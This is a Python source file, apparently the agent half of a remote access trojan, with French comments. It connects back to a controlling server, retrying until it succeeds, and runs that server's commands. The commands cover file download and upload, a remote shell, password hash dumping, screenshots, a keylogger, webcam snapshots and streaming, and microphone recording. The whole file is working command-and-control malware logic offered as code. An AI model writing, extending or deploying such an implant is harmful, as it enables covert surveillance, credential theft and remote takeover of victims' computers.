from pathlib import Path
import socket
import time
from client.config import ADDR, logger
from common.config import DISCONNECT_MESSAGE, FORMAT
from common.protocol import (
    TYPE_ERROR,
    TYPE_FILE,
    TYPE_IMAGE,
    TYPE_TEXT,
    save_file_bytes,
    send_message,
    recv_message,
    read_file_bytes,
)
from client.controller import get_network_config, search_file, run_shell, get_agent_help, hashdump
from client.capture import record_audio, take_screenshot, webcam_snapshot, webcam_stream,start_keylogger,stop_keylogger, get_keylogs


def main() -> None:
    """fonction main de l'agent"""
    logger.info("lancement de l'agent")
    while True:
        try:
            executive_loop()
            break
        except Exception as err:
            logger.warning(f"{err}")
    logger.info("fermeture de l'agent")


def connect_agent(retry_delay: int = 20) -> socket.socket:
    """Tente de se connecter au serveur en boucle jusqu'à réussir."""
    while True:
        agent = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            logger.info(f"Tentative de connexion au serveur {ADDR[0]}:{ADDR[1]}...")
            agent.connect(ADDR)
            logger.info("Connecté au serveur !")
            return agent
        except (ConnectionRefusedError, OSError) as err:
            logger.warning(
                f"Serveur inaccessible {err}. Nouvel essai dans {retry_delay}s...",
            )
            agent.close()
            time.sleep(retry_delay)


def executive_loop():
    """fonction qui execute les cmd du serveur"""
    connection = connect_agent()
    while True:
        type_msg, data_msg = recv_message(connection)
        if type_msg == TYPE_TEXT:
            cmd = data_msg.decode(FORMAT).split(" ")
            if cmd[0] == "help":
                try:
                    send_message(connection, TYPE_TEXT, get_agent_help().encode(FORMAT))
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "shutdown":
                try:
                    send_message(connection, TYPE_TEXT, DISCONNECT_MESSAGE.encode(FORMAT))
                    connection.close()
                    break
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif len(cmd) == 2 and cmd[0] == "download":
                try:
                    chemin = Path(cmd[1])
                    file_data = read_file_bytes(str(chemin))
                    send_message(connection, f"{TYPE_FILE}:download/{chemin.name}", file_data)
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))

            elif len(cmd) == 3 and cmd[0] == "upload":
                try:
                    src = cmd[1]
                    dst = cmd[2]
                    send_message(connection, TYPE_TEXT, f"{TYPE_FILE}:{src}:{dst}".encode(FORMAT))
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "ipconfig":
                try:
                    send_message(connection, TYPE_TEXT, get_network_config().encode(FORMAT))
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif len(cmd) >= 2 and cmd[0] == "search":
                try:
                    send_message(connection, TYPE_TEXT, search_file(" ".join(cmd[1:])).encode(FORMAT))
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "hashdump":
                try:
                    msg_type, data = hashdump()
                    send_message(connection, msg_type, data)
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "shell":
                try:
                    run_shell(connection)
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "screenshot":
                try:
                    send_message(connection, TYPE_IMAGE, take_screenshot())
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif len(cmd) == 2 and cmd[0] == "keylogger":
                if cmd[1] == "start":
                    send_message(connection, TYPE_TEXT, start_keylogger().encode(FORMAT))
                elif cmd[1] == "stop":
                    send_message(connection, TYPE_TEXT, stop_keylogger().encode(FORMAT))
                elif cmd[1] == "dump":
                    send_message(connection, TYPE_TEXT, get_keylogs().encode(FORMAT))
            elif cmd[0] == "webcam_snapshot":
                try:
                    send_message(connection, TYPE_IMAGE, webcam_snapshot())
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))
            elif cmd[0] == "webcam_stream":
                webcam_stream(connection)
            elif len(cmd) ==2 and cmd[0] == "record_audio":
                try:
                    filename = time.strftime("%d-%m-%Y-%H-%M-%S", time.localtime())
                    send_message(connection,f"{TYPE_FILE}:audio/{filename}",record_audio(int(cmd[1])))
                except Exception as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))

            elif cmd[0] == "":
                send_message(connection, TYPE_TEXT, "".encode(FORMAT))

            else:
                send_message(
                    connection,
                    TYPE_TEXT,
                    f"Commande inconnue : {' '.join(cmd)} : taper help pour la iste des commande".encode(
                        FORMAT
                    ),
                )
        elif type_msg.startswith(TYPE_FILE):
            save_file_bytes(type_msg.split(":")[1], data_msg)

        elif type_msg == TYPE_IMAGE:
            pass

        else:
            send_message(connection, TYPE_ERROR, "Type du message pas pris en charge".encode(FORMAT))

if __name__ == "__main__":
    main()

